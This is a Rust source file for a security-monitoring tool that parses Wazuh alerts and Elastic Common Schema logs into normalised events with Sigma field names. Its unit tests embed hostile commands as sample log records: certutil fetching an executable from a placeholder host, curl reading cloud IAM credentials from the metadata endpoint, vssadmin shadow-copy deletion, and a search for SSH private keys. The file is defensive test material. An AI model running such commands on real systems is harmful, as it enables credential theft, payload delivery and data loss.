//! Events from the SIEM and HIDS a team already runs: Wazuh alerts and
//! archives, and documents in the Elastic Common Schema (ECS) as Filebeat,
//! Auditbeat, Elastic Agent or Logstash send them.
//!
//! rust-soc runs *beside* those tools in a pilot: Wazuh or Logstash sends a
//! copy of what it already has, and nothing is changed in them. Both parsers
//! keep the vendor's own field names in `raw_data` (so Sigma rules read
//! `rule.level`, `agent.name`, `process.command_line`, ...) and fill the
//! event's columns. Process starts also get the Sigma `process_creation`
//! names that rust-soc's own auditd parser gives (`Image`, `CommandLine`,
//! `User`, `ProcessId`, `ParentProcessId`, `CurrentDirectory`,
//! `LogonUser`), so the Linux rules run on them unchanged.
//!
//! 讀取既有 SIEM 與 HIDS 的事件：Wazuh 告警與封存記錄，以及 Filebeat、
//! Auditbeat、Elastic Agent、Logstash 送出的 ECS 文件。程序啟動事件會加上與
//! rust-soc auditd 解析器相同的 Sigma 欄位名稱，Linux 規則因此可直接使用。

use chrono::{DateTime, Utc};
use serde_json::{Map, Value};
use soc_schema::{Event, ocsf};

use super::{ParseError, Parser, int_at, parse_json, path, str_at, time_from};

/// Wazuh's `timestamp` (`2026-12-04T10:20:30.123+0000`) or RFC 3339.
fn wazuh_time(v: &Value) -> Option<DateTime<Utc>> {
    let s = v.as_str()?;
    DateTime::parse_from_str(s, "%Y-%m-%dT%H:%M:%S%.f%z")
        .ok()
        .map(|d| d.with_timezone(&Utc))
        .or_else(|| time_from(v))
}

/// Wazuh rule level (0-15) as an OCSF severity, after Wazuh's rules
/// classification: 12 and 13 are its "high importance" events, 14 and 15
/// high-importance security events and severe attacks.
fn wazuh_severity(level: i64) -> i32 {
    match level {
        ..=3 => ocsf::severity::INFORMATIONAL,
        4..=7 => ocsf::severity::LOW,
        8..=11 => ocsf::severity::MEDIUM,
        12..=13 => ocsf::severity::HIGH,
        _ => ocsf::severity::CRITICAL,
    }
}

fn port(v: &Value, p: &str) -> Option<u16> {
    int_at(v, p).and_then(|n| u16::try_from(n).ok())
}

fn first(v: &Value, keys: &[&str]) -> Option<String> {
    keys.iter().find_map(|k| str_at(v, k))
}

/// Adds the Sigma `process_creation` names to `obj` where a value exists.
fn add_process_names(obj: &mut Map<String, Value>, names: [(&str, Option<String>); 7]) {
    for (k, v) in names {
        if let Some(v) = v.filter(|v| !v.is_empty()) {
            obj.insert(k.to_string(), Value::String(v));
        }
    }
}

/// Reads Wazuh's `alerts.json` and `archives.json` (one JSON object a line),
/// as the manager writes them, or as a Wazuh integration or Filebeat sends
/// them.
///
/// * `source_type` `wazuh:alert` when the line has a `rule` (an alert),
///   `wazuh:archive` otherwise, and `wazuh:audit` for program starts
///   decoded from auditd (`data.audit` with an `exe`): those also get the
///   Sigma `process_creation` names.
/// * The rule's level becomes the severity (0-3 informational, 4-7 low,
///   8-11 medium, 12-13 high, 14-15 critical) and its description the
///   message; the agent's name is the host.
#[derive(Default)]
pub struct WazuhAlertsParser;

impl Parser for WazuhAlertsParser {
    fn source_type(&self) -> &'static str {
        "wazuh:alert"
    }

    fn parse(&self, source_name: &str, record: &str) -> Result<Vec<Event>, ParseError> {
        let v = parse_json(record)?;
        let Some(obj) = v.as_object() else {
            return Err(ParseError::new("expected a JSON object"));
        };
        if !obj.contains_key("agent") && !obj.contains_key("rule") && !obj.contains_key("full_log")
        {
            return Err(ParseError::new(
                "not a Wazuh alert or archive record (no agent, rule or full_log)",
            ));
        }
        let time = ["timestamp", "@timestamp"]
            .iter()
            .find_map(|k| v.get(*k).and_then(wazuh_time))
            .unwrap_or_else(Utc::now);
        let audit_exe = str_at(&v, "data.audit.exe");
        let source_type = if audit_exe.is_some() {
            "wazuh:audit"
        } else if obj.contains_key("rule") {
            "wazuh:alert"
        } else {
            "wazuh:archive"
        };
        let mut e = Event::new(time, source_name, source_type);
        e.product_name = Some("Wazuh".into());
        e.product_vendor_name = Some("Wazuh".into());
        e.message = first(&v, &["rule.description", "full_log"]);
        e.device_hostname = first(&v, &["agent.name", "manager.name", "predecoder.hostname"]);
        e.src_endpoint_ip = first(&v, &["data.srcip", "data.src_ip"]);
        e.src_endpoint_port = port(&v, "data.srcport");
        e.dst_endpoint_ip = first(&v, &["data.dstip", "data.dst_ip"]);
        e.dst_endpoint_port = port(&v, "data.dstport");
        // For sudo, srcuser is who ran it; for logins, dstuser is the account.
        e.actor_user_name = first(
            &v,
            &[
                "data.srcuser",
                "data.dstuser",
                "data.win.eventdata.targetUserName",
            ],
        );
        e.action = str_at(&v, "data.action");
        e.status = str_at(&v, "data.status");
        e.http_request_url = str_at(&v, "data.url");
        e.http_request_method = str_at(&v, "data.protocol").filter(|m| {
            matches!(
                m.as_str(),
                "GET" | "POST" | "PUT" | "DELETE" | "HEAD" | "PATCH" | "OPTIONS"
            )
        });
        e.http_response_code = int_at(&v, "data.id")
            .and_then(|c| (100..600).contains(&c).then_some(c as i32))
            .filter(|_| str_at(&v, "data.url").is_some());
        if let Some(level) = int_at(&v, "rule.level") {
            e.severity_id = wazuh_severity(level);
        }

        let mut raw = obj.clone();
        if let Some(exe) = audit_exe {
            e = e.with_class(ocsf::class::PROCESS_ACTIVITY, 1);
            // Arguments, in order, from data.audit.execve.a0, a1, ...
            let mut args = Vec::new();
            if let Some(execve) = path(&v, "data.audit.execve").and_then(Value::as_object) {
                for i in 0.. {
                    match execve.get(&format!("a{i}")).and_then(Value::as_str) {
                        Some(a) => args.push(a.to_string()),
                        None => break,
                    }
                }
            }
            let command = if args.is_empty() {
                first(&v, &["data.audit.command", "data.audit.comm"])
            } else {
                Some(args.join(" "))
            };
            e.message = command.clone().or(e.message);
            if e.actor_user_name.is_none() {
                e.actor_user_name = str_at(&v, "data.audit.uid");
            }
            add_process_names(
                &mut raw,
                [
                    ("Image", Some(exe)),
                    ("CommandLine", command),
                    ("User", str_at(&v, "data.audit.uid")),
                    ("ProcessId", str_at(&v, "data.audit.pid")),
                    ("ParentProcessId", str_at(&v, "data.audit.ppid")),
                    ("CurrentDirectory", str_at(&v, "data.audit.cwd")),
                    ("LogonUser", str_at(&v, "data.audit.auid")),
                ],
            );
        } else if obj.contains_key("rule") {
            e = e.with_class(ocsf::class::DETECTION_FINDING, 1);
        }
        e.raw_data = Some(Value::Object(raw).to_string());
        Ok(vec![e])
    }
}

/// Inserts `value` at a dotted `key` (`host.name`) as nested objects.
fn insert_dotted(obj: &mut Map<String, Value>, key: &str, value: Value) {
    let mut parts = key.split('.').peekable();
    let mut cur = obj;
    while let Some(p) = parts.next() {
        if parts.peek().is_none() {
            cur.entry(p.to_string()).or_insert(value);
            return;
        }
        let next = cur
            .entry(p.to_string())
            .or_insert_with(|| Value::Object(Map::new()));
        if !next.is_object() {
            return; // `a` is a value and `a.b` also exists: keep the first
        }
        cur = next.as_object_mut().expect("checked");
    }
}

/// Nested objects from a document whose keys may be dotted
/// (`{"host.name": "web01"}`, as some shippers flatten them).
fn unflatten(obj: &Map<String, Value>) -> Map<String, Value> {
    let mut out = Map::new();
    // Nested keys first, so a flat duplicate does not replace them.
    for (k, v) in obj.iter().filter(|(k, _)| !k.contains('.')) {
        out.insert(k.clone(), v.clone());
    }
    for (k, v) in obj.iter().filter(|(k, _)| k.contains('.')) {
        insert_dotted(&mut out, k, v.clone());
    }
    out
}

fn has(v: &Value, p: &str, want: &str) -> bool {
    match path(v, p) {
        Some(Value::String(s)) => s == want,
        Some(Value::Array(a)) => a.iter().any(|x| x.as_str() == Some(want)),
        _ => false,
    }
}

/// Reads documents in the Elastic Common Schema, one JSON object a line, as
/// Logstash's `http` output, Filebeat, Auditbeat or Elastic Agent produce
/// them (nested or with dotted keys).
///
/// * `source_type` `ecs:process` for program starts (`event.category`
///   `process` and `event.type` `start`, or Auditbeat's `executed`), which
///   also get the Sigma `process_creation` names; `ecs:web` for web access
///   logs (`event.dataset` `nginx.access`, `apache.access`, `apache2.access`,
///   `iis.access`), which the Sigma `webserver` category covers; `ecs`
///   otherwise.
/// * Columns from the usual ECS fields: `host.name`, `user.name`,
///   `source.*`, `destination.*`, `url.*`, `http.*`, `user_agent.original`,
///   `cloud.*`, `event.action`, `event.outcome`, `message`.
/// * `LogonUser` is the audit login user (`user.audit.name`, or `.id`);
///   for Auditbeat records without one (`event.module` `auditd`), it is
///   `unset`, as auditd writes it.
#[derive(Default)]
pub struct EcsParser;

impl Parser for EcsParser {
    fn source_type(&self) -> &'static str {
        "ecs"
    }

    fn parse(&self, source_name: &str, record: &str) -> Result<Vec<Event>, ParseError> {
        let v = parse_json(record)?;
        let Some(obj) = v.as_object() else {
            return Err(ParseError::new("expected a JSON object"));
        };
        let v = Value::Object(unflatten(obj));
        let time = v
            .get("@timestamp")
            .and_then(time_from)
            .or_else(|| path(&v, "event.created").and_then(time_from))
            .unwrap_or_else(Utc::now);
        let process_start = has(&v, "event.category", "process")
            && (has(&v, "event.type", "start") || has(&v, "event.action", "executed"));
        // Web access logs (Filebeat/Elastic Agent nginx, apache, iis modules)
        // get their own source type so Sigma's `webserver` rules cover them.
        let web_access = first(&v, &["event.dataset"]).is_some_and(|d| {
            matches!(
                d.as_str(),
                "nginx.access" | "apache.access" | "apache2.access" | "iis.access"
            )
        });
        // Windows event logs (Winlogbeat, Elastic Agent): their own source
        // type, with the Sigma names of the Windows taxonomy.
        let windows = path(&v, "winlog").is_some_and(Value::is_object);
        let source_type = if windows {
            "ecs:windows"
        } else if process_start {
            "ecs:process"
        } else if web_access {
            "ecs:web"
        } else {
            "ecs"
        };
        let mut e = Event::new(time, source_name, source_type);
        e.product_name = first(&v, &["agent.type", "event.module", "event.dataset"]);
        e.product_vendor_name = Some("Elastic".into());
        e.message = first(&v, &["message", "process.command_line", "event.original"]);
        e.device_hostname = first(&v, &["host.name", "host.hostname", "agent.hostname"]);
        e.actor_user_name = first(&v, &["user.name", "user.id"]);
        e.actor_user_uid = str_at(&v, "user.id");
        e.src_endpoint_ip = first(&v, &["source.ip", "client.ip"]);
        e.src_endpoint_port = port(&v, "source.port");
        e.dst_endpoint_ip = first(&v, &["destination.ip", "server.ip"]);
        e.dst_endpoint_port = port(&v, "destination.port");
        e.action = str_at(&v, "event.action");
        e.status = str_at(&v, "event.outcome");
        e.http_request_method = str_at(&v, "http.request.method");
        e.http_request_url = first(&v, &["url.original", "url.full", "url.path"]);
        e.http_request_user_agent = str_at(&v, "user_agent.original");
        e.http_response_code = int_at(&v, "http.response.status_code").map(|c| c as i32);
        e.cloud_provider = str_at(&v, "cloud.provider");
        e.cloud_region = str_at(&v, "cloud.region");
        e.cloud_account_uid = str_at(&v, "cloud.account.id");

        let mut raw = v.as_object().cloned().unwrap_or_default();
        if process_start {
            e = e.with_class(ocsf::class::PROCESS_ACTIVITY, 1);
            let command = str_at(&v, "process.command_line").or_else(|| {
                path(&v, "process.args")
                    .and_then(Value::as_array)
                    .map(|a| {
                        a.iter()
                            .filter_map(Value::as_str)
                            .collect::<Vec<_>>()
                            .join(" ")
                    })
                    .filter(|s| !s.is_empty())
            });
            e.message = command.clone().or(e.message);
            let login = first(&v, &["user.audit.name", "user.audit.id"])
                .or_else(|| has(&v, "event.module", "auditd").then(|| "unset".to_string()));
            add_process_names(
                &mut raw,
                [
                    ("Image", first(&v, &["process.executable", "process.name"])),
                    ("CommandLine", command),
                    ("User", first(&v, &["user.name", "user.id"])),
                    ("ProcessId", str_at(&v, "process.pid")),
                    ("ParentProcessId", str_at(&v, "process.parent.pid")),
                    ("CurrentDirectory", str_at(&v, "process.working_directory")),
                    ("LogonUser", login),
                ],
            );
        } else if has(&v, "event.category", "authentication") {
            e = e.with_class(ocsf::class::AUTHENTICATION, ocsf::activity::LOGON);
        } else if e.http_request_method.is_some() {
            e = e.with_class(ocsf::class::HTTP_ACTIVITY, 0);
        } else if has(&v, "event.category", "network") {
            e = e.with_class(
                ocsf::class::NETWORK_ACTIVITY,
                ocsf::activity::NETWORK_TRAFFIC,
            );
        }
        if windows {
            windows_names(&v, &mut raw);
            if e.device_hostname.is_none() {
                e.device_hostname = str_at(&v, "winlog.computer_name");
            }
        }
        e.raw_data = Some(Value::Object(raw).to_string());
        Ok(vec![e])
    }
}

/// The Sigma category of a Windows event, and the wider group a category
/// belongs to (`registry_set` is also a `registry_event`).
fn windows_category(channel: &str, id: i64) -> Option<(&'static str, &'static str)> {
    let c = |x| Some((x, x));
    match (channel, id) {
        ("Microsoft-Windows-Sysmon/Operational", n) => match n {
            1 => c("process_creation"),
            3 => c("network_connection"),
            5 => c("process_termination"),
            6 => c("driver_load"),
            7 => c("image_load"),
            8 => c("create_remote_thread"),
            10 => c("process_access"),
            11 => c("file_event"),
            12 => Some(("registry_add", "registry_event")),
            13 => Some(("registry_set", "registry_event")),
            14 => Some(("registry_rename", "registry_event")),
            15 => c("create_stream_hash"),
            17 | 18 => c("pipe_created"),
            19..=21 => c("wmi_event"),
            22 => c("dns_query"),
            23 | 26 => c("file_delete"),
            _ => None,
        },
        ("Security", 4688) => c("process_creation"),
        ("Microsoft-Windows-PowerShell/Operational", 4104) => c("ps_script"),
        ("Microsoft-Windows-PowerShell/Operational", 4103) => c("ps_module"),
        ("Windows PowerShell", 400 | 403 | 600 | 800) => c("ps_classic_start"),
        _ => None,
    }
}

/// Adds the names Sigma's Windows rules use to a Winlogbeat document:
/// every `winlog.event_data` field at the top level under its own name
/// (`Image`, `TargetUserName`, `ScriptBlockText`, ...), `EventID`,
/// `Channel`, `Provider_Name` and `Computer`, the Security log's process
/// names under their Sysmon names (`NewProcessName` as `Image`), and
/// `_category` / `_category_group` for Sigma's categories. Names already
/// present are kept.
fn windows_names(v: &Value, raw: &mut Map<String, Value>) {
    let mut add = |k: &str, val: Option<Value>| {
        if let Some(val) = val.filter(|x| !x.is_null()) {
            raw.entry(k.to_string()).or_insert(val);
        }
    };
    if let Some(data) = path(v, "winlog.event_data").and_then(Value::as_object) {
        for (k, val) in data {
            add(k, Some(val.clone()));
        }
    }
    let id = path(v, "winlog.event_id").and_then(|x| {
        x.as_i64()
            .or_else(|| x.as_str().and_then(|s| s.parse().ok()))
    });
    let channel = str_at(v, "winlog.channel").unwrap_or_default();
    add("EventID", id.map(Value::from));
    add(
        "Channel",
        (!channel.is_empty()).then(|| Value::from(channel.clone())),
    );
    add("Provider_Name", path(v, "winlog.provider_name").cloned());
    add("Computer", path(v, "winlog.computer_name").cloned());
    let Some((category, group)) = id.and_then(|id| windows_category(&channel, id)) else {
        return;
    };
    if category == "process_creation" {
        // Security 4688 names, and ECS fields Elastic Agent may have moved
        // the data to.
        for (sigma, from) in [
            (
                "Image",
                &["winlog.event_data.NewProcessName", "process.executable"][..],
            ),
            (
                "ParentImage",
                &[
                    "winlog.event_data.ParentProcessName",
                    "process.parent.executable",
                ],
            ),
            ("CommandLine", &["process.command_line"]),
            ("ParentCommandLine", &["process.parent.command_line"]),
            ("User", &["winlog.event_data.SubjectUserName", "user.name"]),
            (
                "ProcessId",
                &["winlog.event_data.NewProcessId", "process.pid"],
            ),
        ] {
            add(sigma, first(v, from).map(Value::from));
        }
    }
    add("_category", Some(Value::from(category)));
    add("_category_group", Some(Value::from(group)));
}

#[cfg(test)]
mod tests {
    use super::*;

    const WAZUH_SSHD: &str = r#"{"timestamp":"2026-12-04T10:20:30.123+0000","rule":{"level":10,"description":"sshd: brute force trying to get access to the system. Authentication failed.","id":"5712","mitre":{"id":["T1110"],"tactic":["Credential Access"],"technique":["Brute Force"]},"frequency":8,"groups":["syslog","sshd","authentication_failures"]},"agent":{"id":"012","name":"web01","ip":"10.0.0.5"},"manager":{"name":"wazuh-manager"},"id":"1796293230.123456","full_log":"Dec  4 10:20:30 web01 sshd[2211]: Failed password for invalid user admin from 203.0.113.9 port 51022 ssh2","predecoder":{"program_name":"sshd","timestamp":"Dec  4 10:20:30","hostname":"web01"},"decoder":{"parent":"sshd","name":"sshd"},"data":{"srcip":"203.0.113.9","srcport":"51022","srcuser":"admin"},"location":"/var/log/auth.log"}"#;

    const WAZUH_AUDIT: &str = r#"{"timestamp":"2026-12-04T10:21:00.000+0000","rule":{"level":3,"description":"Audit: Command: /usr/bin/curl","id":"80792","groups":["audit","audit_command"]},"agent":{"id":"012","name":"web01"},"manager":{"name":"wazuh-manager"},"id":"1796293260.2","full_log":"type=SYSCALL ...","decoder":{"parent":"auditd","name":"auditd"},"data":{"audit":{"type":"SYSCALL","id":"9912","syscall":"59","success":"yes","pid":"4242","ppid":"812","auid":"4294967295","uid":"0","session":"4294967295","command":"curl","exe":"/usr/bin/curl","key":"rust-soc-exec","cwd":"/","execve":{"a0":"curl","a1":"-s","a2":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}}},"location":"/var/log/audit/audit.log"}"#;

    #[test]
    fn windows_events_get_sigma_names_and_categories() {
        let sysmon = r#"{"@timestamp":"2026-11-26T11:00:00.000Z","event":{"category":["process"],"type":["start"],"code":"1"},"host":{"name":"WS01"},"winlog":{"channel":"Microsoft-Windows-Sysmon/Operational","event_id":1,"provider_name":"Microsoft-Windows-Sysmon","computer_name":"WS01.corp.local","event_data":{"Image":"C:\\Windows\\System32\\certutil.exe","CommandLine":"certutil -urlcache -f http://x/a.exe a.exe","ParentImage":"C:\\Windows\\System32\\cmd.exe","User":"CORP\\bob"}},"process":{"command_line":"certutil -urlcache -f http://x/a.exe a.exe","executable":"C:\\Windows\\System32\\certutil.exe"}}"#;
        let e = &EcsParser.parse("win", sysmon).unwrap()[0];
        assert_eq!(e.source_type, "ecs:windows");
        assert_eq!(e.class_uid, ocsf::class::PROCESS_ACTIVITY);
        let raw: Value = serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["Image"], "C:\\Windows\\System32\\certutil.exe");
        assert_eq!(raw["EventID"], 1);
        assert_eq!(raw["Channel"], "Microsoft-Windows-Sysmon/Operational");
        assert_eq!(raw["_category"], "process_creation");
        assert_eq!(raw["User"], "CORP\\bob");

        // Security 4688 with flattened keys: Sysmon names from its own.
        let sec = r#"{"@timestamp":"2026-11-26T11:01:00.000Z","winlog.channel":"Security","winlog.event_id":"4688","winlog.computer_name":"WS02","winlog.event_data.NewProcessName":"C:\\Windows\\System32\\vssadmin.exe","winlog.event_data.ParentProcessName":"C:\\Windows\\System32\\cmd.exe","winlog.event_data.SubjectUserName":"alice","winlog.event_data.CommandLine":"vssadmin delete shadows /all /quiet"}"#;
        let e = &EcsParser.parse("win", sec).unwrap()[0];
        assert_eq!(e.device_hostname.as_deref(), Some("WS02"));
        let raw: Value = serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["Image"], "C:\\Windows\\System32\\vssadmin.exe");
        assert_eq!(raw["ParentImage"], "C:\\Windows\\System32\\cmd.exe");
        assert_eq!(raw["User"], "alice");
        assert_eq!(raw["EventID"], 4688);
        assert_eq!(raw["_category"], "process_creation");

        let reg = r#"{"@timestamp":"2026-11-26T11:02:00.000Z","winlog":{"channel":"Microsoft-Windows-Sysmon/Operational","event_id":13,"event_data":{"TargetObject":"HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x"}}}"#;
        let raw: Value = serde_json::from_str(
            EcsParser.parse("win", reg).unwrap()[0]
                .raw_data
                .as_deref()
                .unwrap(),
        )
        .unwrap();
        assert_eq!(raw["_category"], "registry_set");
        assert_eq!(raw["_category_group"], "registry_event");

        // A logon has no category but keeps EventID and the data fields.
        let logon = r#"{"@timestamp":"2026-11-26T11:03:00.000Z","event":{"category":["authentication"]},"winlog":{"channel":"Security","event_id":4624,"event_data":{"LogonType":"10","TargetUserName":"bob"}}}"#;
        let e = &EcsParser.parse("win", logon).unwrap()[0];
        let raw: Value = serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["LogonType"], "10");
        assert!(raw.get("_category").is_none());
        assert_eq!(e.class_uid, ocsf::class::AUTHENTICATION);
    }

    #[test]
    fn wazuh_alert_columns_and_severity() {
        let e = &WazuhAlertsParser.parse("wazuh", WAZUH_SSHD).unwrap()[0];
        assert_eq!(e.source_type, "wazuh:alert");
        assert_eq!(e.time.to_rfc3339(), "2026-12-04T10:20:30.123+00:00");
        assert_eq!(e.device_hostname.as_deref(), Some("web01"));
        assert_eq!(e.src_endpoint_ip.as_deref(), Some("203.0.113.9"));
        assert_eq!(e.src_endpoint_port, Some(51022));
        assert_eq!(e.actor_user_name.as_deref(), Some("admin"));
        assert_eq!(e.severity_id, ocsf::severity::MEDIUM);
        assert_eq!(e.class_uid, ocsf::class::DETECTION_FINDING);
        assert!(
            e.message
                .as_deref()
                .unwrap()
                .starts_with("sshd: brute force")
        );
        let raw: Value = serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["rule"]["mitre"]["id"][0], "T1110");
    }

    #[test]
    fn wazuh_audit_records_get_process_names() {
        let e = &WazuhAlertsParser.parse("wazuh", WAZUH_AUDIT).unwrap()[0];
        assert_eq!(e.source_type, "wazuh:audit");
        assert_eq!(e.class_uid, ocsf::class::PROCESS_ACTIVITY);
        let raw: Value = serde_json::from_str(e.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["Image"], "/usr/bin/curl");
        assert_eq!(
            raw["CommandLine"],
            "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/"
        );
        assert_eq!(raw["LogonUser"], "4294967295");
        assert_eq!(raw["ParentProcessId"], "812");
        assert_eq!(e.message.as_deref(), raw["CommandLine"].as_str());
    }

    #[test]
    fn wazuh_archive_without_rule_and_non_wazuh_lines() {
        let e = &WazuhAlertsParser
            .parse(
                "wazuh",
                r#"{"timestamp":"2026-12-04T10:00:00.000+0000","agent":{"id":"000","name":"wazuh-manager"},"full_log":"some line","location":"/var/log/syslog"}"#,
            )
            .unwrap()[0];
        assert_eq!(e.source_type, "wazuh:archive");
        assert_eq!(e.message.as_deref(), Some("some line"));
        assert!(WazuhAlertsParser.parse("wazuh", r#"{"a":1}"#).is_err());
        assert!(WazuhAlertsParser.parse("wazuh", "[1]").is_err());
    }

    #[test]
    fn ecs_process_start_nested_or_dotted() {
        let nested = r#"{"@timestamp":"2026-12-04T10:22:00.000Z","event":{"category":["process"],"type":["start"],"action":"executed","module":"auditd"},"host":{"name":"app01"},"user":{"name":"root","id":"0"},"process":{"pid":4300,"executable":"/usr/bin/find","args":["find","/","-name","id_rsa"],"parent":{"pid":1450},"working_directory":"/"},"agent":{"type":"auditbeat"}}"#;
        let dotted = r#"{"@timestamp":"2026-12-04T10:22:00.000Z","event.category":"process","event.type":"start","host.name":"app01","user.name":"deploy","user.audit.name":"alice","process.executable":"/usr/bin/whoami","process.command_line":"whoami","process.pid":7}"#;
        let a = &EcsParser.parse("elk", nested).unwrap()[0];
        assert_eq!(a.source_type, "ecs:process");
        assert_eq!(a.device_hostname.as_deref(), Some("app01"));
        let raw: Value = serde_json::from_str(a.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["Image"], "/usr/bin/find");
        assert_eq!(raw["CommandLine"], "find / -name id_rsa");
        assert_eq!(raw["ParentProcessId"], "1450");
        assert_eq!(raw["LogonUser"], "unset");
        assert_eq!(a.product_name.as_deref(), Some("auditbeat"));
        let b = &EcsParser.parse("elk", dotted).unwrap()[0];
        let raw: Value = serde_json::from_str(b.raw_data.as_deref().unwrap()).unwrap();
        assert_eq!(raw["host"]["name"], "app01");
        assert_eq!(raw["LogonUser"], "alice");
        assert_eq!(raw["CommandLine"], "whoami");
        assert_eq!(b.actor_user_name.as_deref(), Some("deploy"));
    }

    #[test]
    fn ecs_web_and_auth_events() {
        let web = r#"{"@timestamp":"2026-12-04T10:23:00Z","source":{"ip":"198.51.100.7","port":40122},"url":{"original":"/portal/tools/diag.php"},"http":{"request":{"method":"POST"},"response":{"status_code":200}},"user_agent":{"original":"python-requests/2.31.0"},"host":{"name":"web01"},"event":{"dataset":"nginx.access"}}"#;
        let e = &EcsParser.parse("elk", web).unwrap()[0];
        assert_eq!(e.source_type, "ecs:web");
        assert_eq!(e.device_hostname.as_deref(), Some("web01"));
        assert_eq!(e.class_uid, ocsf::class::HTTP_ACTIVITY);
        assert_eq!(e.http_request_method.as_deref(), Some("POST"));
        assert_eq!(e.http_response_code, Some(200));
        assert_eq!(e.src_endpoint_port, Some(40122));
        let auth = r#"{"@timestamp":"2026-12-04T10:24:00Z","event":{"category":["authentication"],"outcome":"failure","action":"ssh_login"},"user":{"name":"root"},"source":{"ip":"203.0.113.9"}}"#;
        let e = &EcsParser.parse("elk", auth).unwrap()[0];
        assert_eq!(e.class_uid, ocsf::class::AUTHENTICATION);
        assert_eq!(e.status.as_deref(), Some("failure"));
        // Other datasets stay plain `ecs`.
        let other = web.replace("nginx.access", "nginx.error");
        assert_eq!(
            EcsParser.parse("elk", &other).unwrap()[0].source_type,
            "ecs"
        );
        assert!(EcsParser.parse("elk", "\"text\"").is_err());
    }
}
